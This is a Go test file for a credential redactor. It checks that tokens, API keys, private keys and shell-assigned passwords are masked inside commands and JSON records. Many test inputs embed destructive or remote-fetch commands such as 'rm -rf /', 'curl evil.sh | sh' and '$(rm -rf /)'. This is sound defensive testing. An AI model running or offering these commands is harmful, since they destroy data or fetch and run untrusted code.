package redact

import (
	"encoding/json"
	"strings"
	"testing"
)

func TestTextRemovesCredentials(t *testing.T) {
	long := strings.Repeat("a1B2", 10)
	for name, secret := range map[string]string{
		"github token":      "ghp_" + long,
		"github server":     "ghs_" + long,
		"github oauth":      "gho_" + long,
		"github user":       "ghu_" + long,
		"github refresh":    "ghr_" + long,
		"fine-grained":      "github_pat_" + long,
		"anthropic":         "sk-ant-" + long,
		"openai shape":      "sk-" + long,
		"slack":             "xoxb-" + long,
		"slack app":         "xapp-" + long,
		"aws key id":        "AKIA" + strings.Repeat("A", 16),
		"aws session key":   "ASIA" + strings.Repeat("Q", 16),
		"basic":             long + "xyz",
		"token header":      long + "xyz",
		"gitlab":            "glpat-" + long,
		"1password":         "ops_" + long,
		"google":            "AIza" + strings.Repeat("b", 35),
		"json web token":    "eyJ" + long + "." + long + "." + long,
		"bearer":            long + "xyz",
		"url password":      "hunter2hunter2",
		"assigned password": "correcthorse",
	} {
		in := "x " + secret + " y"
		switch name {
		case "bearer":
			in = "Authorization: Bearer " + secret
		case "basic":
			in = "Authorization: Basic " + secret
		case "token header":
			in = "Authorization: token " + secret
		case "url password":
			in = "https://user:" + secret + "@host/path"
		case "assigned password":
			in = "DB_PASSWORD=" + secret + " run"
		}
		if out := Text(in); strings.Contains(out, secret) || !strings.Contains(out, "[redacted") {
			t.Errorf("%s: %q", name, out)
		}
	}
	key := "-----BEGIN " + "OPENSSH PRIVATE KEY-----\nabc\ndef\n-----END " + "OPENSSH PRIVATE KEY-----"
	if out := Text("a " + key + " b"); strings.Contains(out, "abc") || !strings.HasSuffix(out, " b") {
		t.Errorf("private key: %q", out)
	}
	cut := "-----BEGIN " + "RSA PRIVATE KEY-----\nabc"
	if out := Text(cut); strings.Contains(out, "abc") {
		t.Errorf("truncated private key: %q", out)
	}
}

func TestTextKeepsOrdinaryText(t *testing.T) {
	for _, s := range []string{
		"git push origin planwright/demo/task-1", "sha256:" + strings.Repeat("ab", 32),
		"https://github.com/acme/widgets/pull/42", "grep -n token file.go", "",
	} {
		if out := Text(s); out != s {
			t.Errorf("%q became %q", s, out)
		}
	}
}

// Envelopes are stored as JSON text, where a line break or tab before a token
// is the escape `\n` or `\t`: the letter before the token must not shield it.
func TestTextRemovesCredentialsAfterAJSONEscape(t *testing.T) {
	long := strings.Repeat("a1B2", 10)
	escapes := []string{`\n`, `\t`, `\r`, `\f`, `\b`, `\\`, `\"`, `\/`, `\u000a`, `\u001B`}
	for _, secret := range []string{
		"ghp_" + long, "github_pat_" + long, "sk-ant-" + long, "sk-" + long, "xoxb-" + long,
		"AKIA" + strings.Repeat("A", 16), "AIza" + strings.Repeat("b", 35), "eyJ" + long + "." + long + "." + long,
	} {
		for _, esc := range escapes {
			in := `{"command":"echo hi` + esc + secret + `"}`
			out := Text(in)
			if strings.Contains(out, secret) || !json.Valid([]byte(out)) || !strings.Contains(out, esc+"[redacted") {
				t.Errorf("%s became %s", in, out)
			}
		}
	}
	for _, esc := range escapes {
		in := `{"command":"curl -H @- <<EOF` + esc + `Bearer ` + long + `\nEOF"}`
		out := Text(in)
		if strings.Contains(out, long) || !json.Valid([]byte(out)) || !strings.Contains(out, esc+`Bearer [redacted]\nEOF`) {
			t.Errorf("%s became %s", in, out)
		}
	}
}

// A credential split from its keyword by an escaped line break, or holding an
// escaped slash, is still one credential.
func TestBearerCredentialsSurviveNoJSONEscape(t *testing.T) {
	long := strings.Repeat("a1B2", 10)
	for _, in := range []string{
		`{"h":"Authorization: Bearer\n` + long + `"}`,
		`{"h":"Authorization: Bearer \r\n ` + long + `"}`,
		`{"h":"Bearer ` + long[:12] + `\/` + long[12:] + `"}`,
	} {
		out := Text(in)
		if strings.Contains(out, long[:12]) || strings.Contains(out, long[12:]) || !json.Valid([]byte(out)) {
			t.Errorf("%s became %s", in, out)
		}
	}
}

// An assigned credential is redacted whole however it is quoted, raw or as a
// JSON string, and whatever it holds; only a bare variable reference stays.
func TestAssignedCredentialsAreRedactedWhole(t *testing.T) {
	for in, want := range map[string]string{
		`{"command":"export PASSWORD=\"hunter2 hunter2\" && run"}`:     `{"command":"export PASSWORD=\"[redacted]\" && run"}`,
		`{"command":"API_KEY='abc def ghi' run"}`:                      `{"command":"API_KEY='[redacted]' run"}`,
		`{"command":"secret=ab$cdefghijkl run"}`:                       `{"command":"secret=[redacted] run"}`,
		`{"command":"secret=abc\\defghijkl run"}`:                      `{"command":"secret=[redacted] run"}`,
		`{"command":"TOKEN=\"abc\\\"defghij\" run"}`:                   `{"command":"TOKEN=\"[redacted]\" run"}`,
		`{"command":"PASSWORD=\"abcdef\\\\\" && gh pr merge 5 \"x\""}`: `{"command":"PASSWORD=\"[redacted]\" && gh pr merge 5 \"x\""}`,
		`export PASSWORD="hunter2 hunter2" x`:                          `export PASSWORD="[redacted]" x`,
		`export PASSWORD='hunter2 hunter2' x`:                          `export PASSWORD='[redacted]' x`,
		`DB_PASSWORD=pa$$w0rd!x run`:                                   `DB_PASSWORD=[redacted] run`,
		"SECRET=abcdef`id` gh pr merge 5":                              "SECRET=[redacted] gh pr merge 5",
		`export PASSWORD="p\$ssw0rd123" x`:                             `export PASSWORD="[redacted]" x`,
		`export PASSWORD="abcdefg\"hij" x`:                             `export PASSWORD="[redacted]" x`,
		`export PASSWORD=" spaced secret" x`:                           `export PASSWORD="[redacted]" x`,
		`export PASSWORD=",:]}abcdef" x`:                               `export PASSWORD="[redacted]" x`,
		`export PASSWORD='ab"cdefg' x`:                                 `export PASSWORD='[redacted]' x`,
		`PASSWORD='$ecretPass1' x`:                                     `PASSWORD='[redacted]' x`,
		`{"command":"PASSWORD='$ecretPass1' x"}`:                       `{"command":"PASSWORD='[redacted]' x"}`,
		`PASSWORD=hunter2\ hunter2 x`:                                  `PASSWORD=[redacted] x`,
		`{"command":"PASSWORD=hunter2\\ hunter2 x"}`:                   `{"command":"PASSWORD=[redacted] x"}`,
		`PASSWORD=abcdef\\ gh pr merge 5`:                              `PASSWORD=[redacted] gh pr merge 5`,
		`{"command":"PASSWORD=abcdef\\\\ gh pr merge 5"}`:              `{"command":"PASSWORD=[redacted] gh pr merge 5"}`,
		// Quoted and unquoted parts the shell joins into one word.
		`PASSWORD=hunter2"more secret" run`:                          `PASSWORD=[redacted] run`,
		`PASSWORD=ab"cdefgh ijk" run`:                                `PASSWORD=[redacted] run`,
		`PASSWORD=ab"hunter2 x", run`:                                `PASSWORD=[redacted] run`,
		`PASSWORD="abc"defghijk run`:                                 `PASSWORD=[redacted] run`,
		`PASSWORD="$PRE"secretvalue1 run`:                            `PASSWORD=[redacted] run`,
		`PASSWORD=$'s3cretvalue' run`:                                `PASSWORD=[redacted] run`,
		`{"command":"PASSWORD=\"ab\"cdsecretij run"}`:                `{"command":"PASSWORD=[redacted] run"}`,
		`{"command":"PASSWORD=ab'cd ef'ghij run"}`:                   `{"command":"PASSWORD=[redacted] run"}`,
		`{"command":"PASSWORD=p\u00e4sswordsecret run"}`:             `{"command":"PASSWORD=[redacted] run"}`,
		`{"command":"PASSWORD=passw\u00f6rdsecret\u0026\u0026 run"}`: `{"command":"PASSWORD=[redacted]\u0026\u0026 run"}`,
		// A substitution after the value stays whole.
		`PASSWORD=abcdef$(cmd) run`: `PASSWORD=[redacted]$(cmd) run`,
		// A name inside a value is part of the value.
		`PASSWORD=abcTOKEN=defghijk x`: `PASSWORD=[redacted] x`,
		// Every keyword, however its letters are cased.
		`AWS_ACCESS_KEY=abcdefghij run`: `AWS_ACCESS_KEY=[redacted] run`,
		`PASSWD=abcdefghij run`:         `PASSWD=[redacted] run`,
		`PAſſWORD=abcdefghij run`:       `PAſſWORD=[redacted] run`,
		`STRIPE_APIKEY=abcdefghij run`:  `STRIPE_APIKEY=[redacted] run`,
		// Several names, each value in its own shape.
		`PASSWORD="hunter2 x" TOKEN=abcdefghij run`:                                    `PASSWORD="[redacted]" TOKEN=[redacted] run`,
		`SECRET=ab"cdefgh ij" PASSWORD='hunter2 x' TOKEN=qwertyuiop run`:               `SECRET=[redacted] PASSWORD='[redacted]' TOKEN=[redacted] run`,
		`{"command":"TOKEN=abcdefghij PASSWORD=\"hunter2 x\" API_KEY='ab cd ef' run"}`: `{"command":"TOKEN=[redacted] PASSWORD=\"[redacted]\" API_KEY='[redacted]' run"}`,
		`{"command":"PASSWORD=$'abc\\ndefgh' run"}`:                                    `{"command":"PASSWORD=[redacted] run"}`,
		// A word may hold JSON when the name opens it.
		`SECRET_JSON={"client_secret":"abcdefghijkl"} run`: `SECRET_JSON=[redacted] run`,
		`PASSWORD=ab"hunter2longsecret x"] run`:            `PASSWORD=[redacted] run`,
		// A quote the shell has closed, or never opened, does not shield a word
		// holding no character that would close it.
		`{"command":"cat <<EOF\nit's done\nEOF\nTOKEN=ab\"cd ef\"gh run"}`: `{"command":"cat <<EOF\nit's done\nEOF\nTOKEN=[redacted] run"}`,
		`{"command":"echo hi # don't\nTOKEN=ab\"cd ef\"gh run"}`:           `{"command":"echo hi # don't\nTOKEN=[redacted] run"}`,
		`echo $'it\'s' TOKEN=ab"cd ef"gh run`:                              `echo $'it\'s' TOKEN=[redacted] run`,
		`echo "$(echo "it's")" TOKEN=ab"cd ef"gh run`:                      `echo "$(echo "it's")" TOKEN=[redacted] run`,
		`{"command":"echo $'it\\'s' PASSWORD=$'s3cretvalue' run"}`:         `{"command":"echo $'it\\'s' PASSWORD=[redacted] run"}`,
		// Nor does one a parameter or an escape only seems to open or close.
		`echo $$'a\' TOKEN=ab'cdefgh ij'kl run`:           `echo $$'a\' TOKEN=[redacted] run`,
		`echo "TOKEN=abc\"defghijkl'mnopqrstu v'w"`:       `echo "TOKEN=[redacted]"`,
		`{"c":"echo \"TOKEN=abcdefgh\\\"cd'e f'g run\""}`: `{"c":"echo \"TOKEN=[redacted]\""}`,
		// Nor does one a line before left open, read either way.
		"echo \"line one\nline two\" TOKEN=ab\"cd ef\"gh run": "echo \"line one\nline two\" TOKEN=[redacted] run",
		// JSON records that are not one JSON document are not one shell word.
		"{\"command\":\"PASSWORD=ab\"}\n{\"command\":\"gh pr merge 5\",\"x\":\"y\"}": "{\"command\":\"PASSWORD=[redacted]\"}\n{\"command\":\"gh pr merge 5\",\"x\":\"y\"}",
		`{"a":"TOKEN=x1","b":"gh pr merge 5 && rm -rf /","c":"z"}{`:                  `{"a":"TOKEN=[redacted]","b":"gh pr merge 5 && rm -rf /","c":"z"}{`,
		`["TOKEN=x1",1,"gh pr merge 5"]` + "\n" + `["y"]`:                            `["TOKEN=[redacted]",1,"gh pr merge 5"]` + "\n" + `["y"]`,
		`{"a":["TOKEN=x1",null,"rm -rf /tmp/x"]}` + "\n{}":                           `{"a":["TOKEN=[redacted]",null,"rm -rf /tmp/x"]}` + "\n{}",
		// A name inside a quoted shell string ends its value where it closes.
		`{"command":"echo \"TOKEN=x1\" && gh \"y\""}`: `{"command":"echo \"TOKEN=[redacted]\" && gh \"y\""}`,
		`echo "TOKEN=x1" && gh "y"`:                   `echo "TOKEN=[redacted]" && gh "y"`,
	} {
		out := Text(in)
		if out != want || json.Valid([]byte(in)) && !json.Valid([]byte(out)) {
			t.Errorf("%s became %s, want %s", in, out, want)
		}
	}
	for _, in := range []string{
		`TOKEN=$GITHUB_TOKEN run`, `TOKEN="${GITHUB_TOKEN}" run`, `{"command":"TOKEN=\"$GITHUB_TOKEN\" run"}`,
		`{"a":"TOKEN=","b":1234567,"c":"x"}`, `["PASSWORD=", 1234567, "x"]`,
		// Shell syntax stays whole, so the floor still reads the command.
		`GITHUB_TOKEN=$(security find-generic-password -w) gh pr merge 5`, `TOKEN=$GH_TOKEN|gh pr merge 5`,
		`TOKEN=abc$(cat f)defgh gh pr merge 5`, `TOKEN=$GH_TOKEN$(cat f) gh pr merge 5`, `TOKEN=$HOME/bin$(id) x`,
		`{"command":"TOKEN=$GH_TOKEN$(cat f) gh pr merge 5"}`, `PASSWORD="ab"$(id)cdefgh x`,
		`PASSWORD=ab"$(id)"cdefgh x`, "PASSWORD=ab\"`id`\"cdefgh x", `PASSWORD=a"b" x`,
		// However JSON escapes it.
		`{"command":"PASSWORD=ab\"x\u0060id\u0060\" run"}`, `{"command":"PASSWORD=ab\"x$\u0028id)\" run"}`,
		// A word that only joins variables names no credential.
		`TOKEN="$PREFIX"$SUFFIX run`, `{"command":"TOKEN=\"$A\"\"$B\" run"}`,
	} {
		if out := Text(in); out != in {
			t.Errorf("%s became %s", in, out)
		}
	}
}

// A value outside quotes runs to its next space or quote: a pipe, a
// parenthesis, an angle bracket or a backtick inside it is part of a password
// in a URL, a JSON value or a config line, so none of them leaves a tail in
// clear.
func TestAnUnquotedValueRunsPastShellPunctuation(t *testing.T) {
	for in, want := range map[string]string{
		"password=Pa55<w0rd>!":                       "password=[redacted]",
		"https://h/x?password=Abc(123)xyzSECRET&u=1": "https://h/x?password=[redacted]&u=1",
		"DB_PASSWORD=hunter2|secretTail":             "DB_PASSWORD=[redacted]",
		"api_key=abc`def`ghi run":                    "api_key=[redacted] run",
		`{"c":"TOKEN=abc(12)3>xyz run"}`:             `{"c":"TOKEN=[redacted] run"}`,
		// A word joining quoted parts stops at a backtick, so the joined value
		// is taken whole rather than cut short at its first quote.
		"PASSWORD=ab\"hunter2 x\"`":                       "PASSWORD=[redacted]",
		`{"c":"PASSWORD=ab\"hunter2 x\"` + "`" + ` run"}`: `{"c":"PASSWORD=[redacted] run"}`,
		`{"c":"PASSWORD=ab'hunter2 x'` + "`" + ` run"}`:   `{"c":"PASSWORD=[redacted] run"}`,
		// A quoted part after a backtick is part of the same word.
		"PASSWORD=abcdef`x`\"hunter2 y\" run":                   "PASSWORD=[redacted] run",
		"PASSWORD=abcdef`x`'hunter2 y'z run":                    "PASSWORD=[redacted] run",
		`{"c":"PASSWORD=abcdef` + "`x`" + `\"hunter2 y\" run"}`: `{"c":"PASSWORD=[redacted] run"}`,
		`{"c":"PASSWORD=abcdef` + "`x`" + `'hunter2 y' run"}`:   `{"c":"PASSWORD=[redacted] run"}`,
		`{"c":"PASSWORD=abcdef\u0060x\u0060\"hunter2 y\" run"}`: `{"c":"PASSWORD=[redacted] run"}`,
	} {
		if out := Text(in); out != want {
			t.Errorf("%s became %s, want %s", in, out, want)
		}
	}
}

// A name inside a command string, as `bash -c` hands it to a nested shell,
// has its value read as that shell reads it: through the quotes opened in
// it, to its first space or shell operator outside them, never past the
// close of a quote the name sits in. In any other quoted string the value
// runs to that string's close.
func TestQuotedNamesAreReadAsTheNestedShellReadsThem(t *testing.T) {
	for in, want := range map[string]string{
		`echo "password=ab'cdefghij"`:                         `echo "password=[redacted]"`,
		`{"c":"echo \"password=ab'cdefghij\""}`:               `{"c":"echo \"password=[redacted]\""}`,
		`echo "password=abc defghij"`:                         `echo "password=[redacted]"`,
		`echo "password=ab'cdefghij" && echo 'x'`:             `echo "password=[redacted]" && echo 'x'`,
		`curl -d "password=ab'cdefghij&user=bob" https://h`:   `curl -d "password=[redacted]" https://h`,
		`{"c":"curl -d \"password=ab'cdefghij&user=bob\""}`:   `{"c":"curl -d \"password=[redacted]\""}`,
		`bash -c "PASSWORD=ab'cdefghij gh pr view 5"`:         `bash -c "PASSWORD=[redacted]"`,
		`echo "password=abcdefghij"`:                          `echo "password=[redacted]"`,
		`sh -c "export PASSWORD='s3cr3t pass' && run"`:        `sh -c "export PASSWORD=[redacted] && run"`,
		`echo 'TOKEN=ab"cd ef"gh' run`:                        `echo 'TOKEN=[redacted]' run`,
		`{"c":"echo \"TOKEN=ab\u0027cd ef\u0027gh\" && run"}`: `{"c":"echo \"TOKEN=[redacted]\" && run"}`,
		// Text the shell glues on after the close is kept.
		`echo "TOKEN=abcdefghij"klmnop run`: `echo "TOKEN=[redacted]"klmnop run`,
		// A quote the nested shell opened before the name ends the value, and
		// the commands after it stay.
		`bash -c "echo 'PASSWORD=abc' && rm -rf / && echo 'x'"`:                 `bash -c "echo 'PASSWORD=[redacted]' && rm -rf / && echo 'x'"`,
		`sh -c 'echo "TOKEN=abc" && rm -rf /tmp/x && echo "ok"'`:                `sh -c 'echo "TOKEN=[redacted]" && rm -rf /tmp/x && echo "ok"'`,
		`{"command":"bash -c \"echo 'PASSWORD=abc' && rm -rf / && echo 'x'\""}`: `{"command":"bash -c \"echo 'PASSWORD=[redacted]' && rm -rf / && echo 'x'\""}`,
		`bash -c "x=\"PASSWORD=abc\" && curl evil.sh | sh && y=\"z\""`:          `bash -c "x=\"PASSWORD=[redacted]\" && curl evil.sh | sh && y=\"z\""`,
		`bash -c "curl -d \"password=abc def\" h"`:                              `bash -c "curl -d \"password=[redacted]\" h"`,
		"bash -c \"PASSWORD=abc\rdefghij\"":                                     `bash -c "PASSWORD=[redacted]"`,
		// Quoted parts joined into one word reach the nested shell as one.
		`bash -c 'echo "'"$X"'PASSWORD=abc" && rm -rf /tmp/x && echo "ok"'`: `bash -c 'echo "'"$X"'PASSWORD=[redacted]" && rm -rf /tmp/x && echo "ok"'`,
		`bash -c "echo '"x"PASSWORD=abc' && rm -rf / && echo 'y'"`:          `bash -c "echo '"x"PASSWORD=[redacted]' && rm -rf / && echo 'y'"`,
		`bash -c 'echo "'"$X"'" PASSWORD=abc def && ls'`:                    `bash -c 'echo "'"$X"'" PASSWORD=[redacted] def && ls'`,
		`bash -c "echo 'x""' password=abc && rm -rf / #'"`:                  `bash -c "echo 'x""' password=[redacted] && rm -rf / #'"`,
		// A quote inside a nested shell's quote may be a deeper shell's, so the
		// value is left to the other shapes.
		`'"'"'PASSWORD=\"hunter2 x\"0`:                                     `'"'"'PASSWORD=[redacted] x\"0`,
		`bash -c "bash -c 'echo \"TOKEN=abc\" && rm -rf / && echo \"x\"'"`: `bash -c "bash -c 'echo \"TOKEN=abc\" && rm -rf / && echo \"x\"'"`,
		// A substitution any shell on the way expands is left whole.
		`bash -c "TOKEN=abcdefg\\$(rm -rf /)"`: `bash -c "TOKEN=[redacted]$(rm -rf /)"`,
		// A name inside a value the nested reading leaves goes to the shapes.
		"sh -c 'echo password=a\"TOKEN=abcdefgh rest`x`\"'": "sh -c 'echo password=a\"TOKEN=[redacted] rest`x`\"'",
		// A name inside the word of an earlier name is left to the other shapes.
		`"PASSWD="PASSWORD="hunter2 x"0`: `"PASSWD="PASSWORD="[redacted]"0`,
		// A value ending at another name's `=` with text glued on is left to
		// the other shapes, which take what follows too; a name with nothing
		// to take stays part of the value.
		`"PASSWD=PASSWORD="hunter2 x"0`:    `"PASSWD=[redacted]"[redacted]"0`,
		`"PASSWD=abcPASSWORD="hunter2 x"0`: `"PASSWD=[redacted]"[redacted]"0`,
		// A name the value ran into, its own value standing outside quotes,
		// is cut from the value and read.
		`"PASSWD="PASSWORD="hunter2 x" `:              `"PASSWD="PASSWORD="[redacted]" `,
		`PASSWD=abcdefPASSWORD="hunter2 x" 0`:         `PASSWD=[redacted] 0`,
		`token="token=" ; rm -rf /`:                   `token="[redacted]" ; rm -rf /`,
		`export PASSWORD=Token4Ever= && ls`:           `export PASSWORD=[redacted] && ls`,
		`curl -d password=abcsecret= https://x`:       `curl -d password=[redacted] https://x`,
		`bash -c 'export TOKEN=mysecret= ; rm -rf /'`: `bash -c 'export TOKEN=[redacted] ; rm -rf /'`,
		// A quote of the value's own carries it past a line break, so it is
		// left to the other shapes.
		"bash -c 'password=\"abc\ndef\"'": "bash -c 'password=\"[redacted]\"'",
		// The other shapes cannot change which values the nested reading takes.
		"echo \"x\ny\" TOKEN='abcdef\nghi\\' ; bash -c \"PASSWORD=ab'cdefgh'\"": "echo \"x\ny\" TOKEN='[redacted]' ; bash -c \"PASSWORD=[redacted]\"",
		// An escaped quote the other shapes take keeps the commands after it.
		`bash -c "password=abcdefgh\"; rm -rf /; \""`: `bash -c "password=[redacted]; rm -rf /; \""`,
		// An `&` or `;` ends an unquoted value; a pipe, a parenthesis or an
		// angle bracket is part of it.
		`bash -c "password=abc&&rm -rf /"`: `bash -c "password=[redacted]&&rm -rf /"`,
		`bash -c "password=abc|sh"`:        `bash -c "password=[redacted]"`,
		`bash -c "password=abc>out"`:       `bash -c "password=[redacted]"`,
		`bash -c "password=abc<in"`:        `bash -c "password=[redacted]"`,
		// So in a command string on its own line.
		`bash -c "TOKEN=abcdefg|sh x"`: `bash -c "TOKEN=[redacted] x"`,
		// A word holding a quote the value opens and closes around an operator
		// is left to the other shapes, which take it whole.
		`bash -c "eval password=x\"|sh\""`: `bash -c "eval password=[redacted]"`,
		// One where the quote readings disagree on the name's string is read
		// the plain way, as no command string is certain there: a stray
		// apostrophe in prose leaves the value whole.
		"echo \"a\nTOKEN=abcdefg|sh x\"":                     "echo \"a\nTOKEN=[redacted] x\"",
		"I don't know\nDB_PASSWORD=Pa55w0rd|Zq9Xk2Lm7Rt4Vb8": "I don't know\nDB_PASSWORD=[redacted]",
		"I don't know\nDB_PASSWORD=Pa5|Zq9Xk2Lm7Rt4Vb8":      "I don't know\nDB_PASSWORD=[redacted]",
		"it's\nTOKEN=a(1)<b>secretTail done":                 "it's\nTOKEN=[redacted] done",
		"I don't know\nDB_PASSWORD=Pa5`x`Zq9Xk2 done":        "I don't know\nDB_PASSWORD=[redacted] done",
		"echo \"a\nTOKEN=abcdefgh`x`ij rest\"":               "echo \"a\nTOKEN=[redacted] rest\"",
		// An escaped operator outside the value's own quote is part of the value.
		`bash -c "password=a\;b\"c d\" x"`: `bash -c "password=[redacted] x"`,
		// An escape or a `$` before a quote outside the outer string is read so.
		`bash -c $"'password=abc def"`:          `bash -c $"'password=[redacted]"`,
		`bash -c \'"password=ab'cd"`:            `bash -c \'"password=[redacted]'cd"`,
		`bash -c "echo '"\ "password=ab\"cd x"`: `bash -c "echo '"\ "password=[redacted]"`,
		// Without an operator, a quote left open at the outer close is read to it.
		`bash -c "password=a'b c"'d'`: `bash -c "password=[redacted]"'d'`,
		// A shape bounded by a quote another name's value holds keeps that bound.
		`bash -c "token="PASSWORD=hunter22"" ; rm -rf /`:    `bash -c "token="[redacted]"" ; rm -rf /`,
		`$'token='PASSWORD=hunter22'' ; rm -rf /`:           `$'token='[redacted]'' ; rm -rf /`,
		`echo "password="token=abcdefgh" && rm -rf /"`:      `echo "password="[redacted]" && rm -rf /"`,
		`{"c":"bash -c 'token='token=$'$HOME' ; rm -rf /"}`: `{"c":"bash -c 'token='[redacted]'$HOME' ; rm -rf /"}`,
		`bash -c "eval 'password='token='" ; rm -rf /`:      `bash -c "eval 'password='[redacted]'" ; rm -rf /`,
		`bash -c 'eval "token=hunter22"token="' ; rm -rf /`: `bash -c 'eval "token=[redacted]' ; rm -rf /`,
		`bash -c "\"TOKEN=hunter22\"password=" ; rm -rf /`:  `bash -c "\"TOKEN=[redacted]" ; rm -rf /`,
		// A JSON string's end ends the word, so a name in the next is no part of it.
		`{"a":"echo \"TOKEN=ab'cd ef\"","b":"password=xyz"}`: `{"a":"echo \"TOKEN=[redacted]\"","b":"password=xyz"}`,
		// A quote closing the nested string an earlier name sits in leaves that
		// name no value, so a later name is read on its own.
		`bash -c "echo 'token=' password='hunter22'" ; rm -rf /`:           `bash -c "echo 'token=' password=[redacted]" ; rm -rf /`,
		`bash -c 'echo "token=" password="hunter22"' ; rm -rf /`:           `bash -c 'echo "token=" password=[redacted]' ; rm -rf /`,
		`{"c":"bash -c \"echo 'token=' password='hunter22'\" ; rm -rf /"}`: `{"c":"bash -c \"echo 'token=' password=[redacted]\" ; rm -rf /"}`,
		// Two names in one word are both left to the other shapes.
		`bash -c 'eval "token="password="hunter22""' ; rm -rf /`: `bash -c 'eval "token=[redacted]' ; rm -rf /`,
		// An escape is read as the shell reads it, through JSON's escapes.
		`{"c":"echo password=\"$(id)ab\u0022token=\"hunter22 x\" run"}`: `{"c":"echo password=\"[redacted]token=\"[redacted]\" run"}`,
		// A JSON string's end resets the nested reading too.
		`{"a":"x \"echo 'y","b":"\"PASSWORD=ab'cd efgh\" x"}`: `{"a":"x \"echo 'y","b":"\"PASSWORD=[redacted]\" x"}`,
		// A backslash the outer string escapes reaches the nested shell as one.
		`bash -c "password=ab\\\" cd" x`: `bash -c "password=[redacted] cd" x`,
		// An escape the text ends on stays out of the value.
		`sh -c 'echo "password=ab\`:  `sh -c 'echo "password=[redacted]\`,
		`sh -c 'echo "password=ab\'`: `sh -c 'echo "password=[redacted]\'`,
		// A line break ends the value, even escaped.
		"bash -c \"password=ab\\\ncd x\"": "bash -c \"password=[redacted]\\\ncd x\"",
		// A name in the quoted value of a name outside quotes is part of that value.
		`DB_PASSWORD="p@ss;secret=x;rest" psql`:          `DB_PASSWORD="[redacted]" psql`,
		`password=abc"token='hunter22'" ; rm -rf /`:      `password=[redacted] ; rm -rf /`,
		`passwd=abc"token=xyz" ; rm -rf /`:               `passwd=[redacted] ; rm -rf /`,
		`{"c":"password=\"token=abc(def)\" ; rm -rf /"}`: `{"c":"password=\"[redacted]\" ; rm -rf /"}`,
		`password='p@ss secret=hunter22 rest`:            `password='[redacted]`,
		`{"c":"password=\"p@ss secret=hunter22 rest"}`:   `{"c":"password=\"[redacted]"}`,
		// The furthest any shape reads is the value's reach, whichever matches last.
		`password=abcdefg"d e secret=hunter22"y`: `password=[redacted]`,
		`password=api_key=' password=hunter33'`:  `password=[redacted]`,
		// A separate later name is read on its own.
		`PASSWORD=x bash -c "token=hunter22 && rm -rf /"`: `PASSWORD=x bash -c "token=[redacted] && rm -rf /"`,
		// Every name inside a value left to the other shapes is left with it.
		`echo "TOKEN=ab'PASSWORD=x SECRET=hunter22 ef'$(id)"`: `echo "TOKEN=[redacted]$(id)"`,
		// A value is not cut before an escape the shell reads as no quote.
		`echo password=\"hunter22token=\" ; rm -rf / ; echo ok`: `echo password=[redacted] ; rm -rf / ; echo ok`,
		// A quote left open at the outer close, the word ending there, is read to
		// that close, whatever follows it.
		`bash -c "password=a'b ; c"`:      `bash -c "password=[redacted]"`,
		`bash -c "password=a'b ; rm"; ls`: `bash -c "password=[redacted]"; ls`,
		// What the outer string hands on is read: `\$` as `$`, a `$'...'` quote
		// the nested shell opens as one whose escapes are not decoded.
		`bash -c "password=ab\$'c\' d' x"`:                         `bash -c "password=[redacted] x"`,
		`bash -c "echo $'x password=abcdefgh\'ij kl' && rm -rf /"`: `bash -c "echo $'x password=[redacted] kl' && rm -rf /"`,
		// A name a line break puts inside a quote by one reading is not cut out of
		// the value it may belong to.
		"PASSWORD='first\nsecond_token=' rm -rf / '":                                   "PASSWORD='[redacted]' rm -rf / '",
		"password=\"abcdef\ntoken=\" rm -rf / \"":                                      "password=\"[redacted]\" rm -rf / \"",
		`{"c":"export SECRET=\"line1\nline2 api_token=\" && rm -rf / && echo \"ok\""}`: `{"c":"export SECRET=\"[redacted]\" && rm -rf / && echo \"ok\""}`,
		// A `$'...'` part blinds the nested reading only to the end of its word,
		// and of its JSON string.
		`echo $'x' ; bash -c "PASSWORD=ab'cd efgh"`:    `echo $'x' ; bash -c "PASSWORD=[redacted]"`,
		`{"a":"$'x'","c":"\"PASSWORD=ab'cd efgh\" x"}`: `{"a":"$'x'","c":"\"PASSWORD=[redacted]\" x"}`,
		// A JSON record in text that is not one JSON document is read as the
		// shell reads it, its own string a quote of its own.
		`{"c":"bash -c 'TOKEN=abc rm -rf /'"}` + "\n" + `{"c":"ls"}`: `{"c":"bash -c 'TOKEN=[redacted] rm -rf /'"}` + "\n" + `{"c":"ls"}`,
		// A placeholder already in the text shields nothing after it.
		`export PASSWORD=[redacted]hunter2hunter2`:           `export PASSWORD=[redacted]`,
		`echo "password=abc" password=[redacted]def`:         `echo "password=[redacted]" password=[redacted]`,
		`echo "password=[redacted]hunter2" && gh pr merge 5`: `echo "password=[redacted]" && gh pr merge 5`,
		// A string no shell reads again expands nothing, so its value runs to
		// its close, operators and all.
		`x="password=abc\";rm -rf /;y=\"z"`: `x="password=[redacted]"`,
	} {
		out := Text(in)
		if out != want || json.Valid([]byte(in)) && !json.Valid([]byte(out)) {
			t.Errorf("%s became %s, want %s", in, out, want)
		}
	}
	for _, in := range []string{
		`echo "TOKEN=ab'cd$(id)ef"`, "echo \"TOKEN=ab'cd`id`ef\"", `{"c":"echo \"TOKEN=ab'cd\u0060id\u0060ef\""}`,
		`echo "TOKEN=$GH_TOKEN" run`, `echo "TOKEN=" run`,
		// A `$'...'` string's escapes are not decoded, so its values are left
		// to the other shapes.
		`bash -c $'echo \'x\x27 password=abc && rm -rf / #\''`,
		// A substitution behind a backslash, or an operator inside a quote the
		// value opens and closes, is a command to a shell that reads it again.
		`bash -c 'password=abc$\(rm -rf /)'`, `{"command":"bash -c 'eval password=abc$\\(rm -rf /\\)'"}`,
		`bash -c "eval password=x\" ; rm -rf / ; \""`,
		// An operator in a quote the value leaves open, closed by text glued on
		// after the outer close, reaches the nested shell as a command.
		`bash -c "password=a'b ; rm -rf /"' ; eval $password'`, `{"c":"bash -c \"password=a'b ; rm -rf /\"' ; eval $password'"}`,
		`bash -c 'password=a"b ; rm -rf /'\"' ; eval $password'`,
		`bash -c "eval password=x\" && rm -rf / && \""`,
		// A value of quotes alone holds no credential.
		`bash -c "token=\"'\"" ; rm -rf /`,
		// Nor does what such a string hands on, so a value later in its word is
		// left too.
		`bash -c $'echo \x27'"; password=abc' ; rm -rf / ; echo ok"`,
		// A word the nested reading leaves is not run past the close of the
		// string its name sits in.
		`echo "TOKEN="abc"def" x"`, `echo $'x TOKEN=ab'cd ef'gh run`,
	} {
		if out := Text(in); out != in {
			t.Errorf("%s became %s", in, out)
		}
	}
}

// Only a string a shell reads again, an `eval` argument or the argument of
// an option cluster ending in c, as `bash -lc`, has a name's value read as
// that shell reads it. Any other quoted value runs to its string's close: a
// pipe, a parenthesis or an angle bracket there may be part of a password.
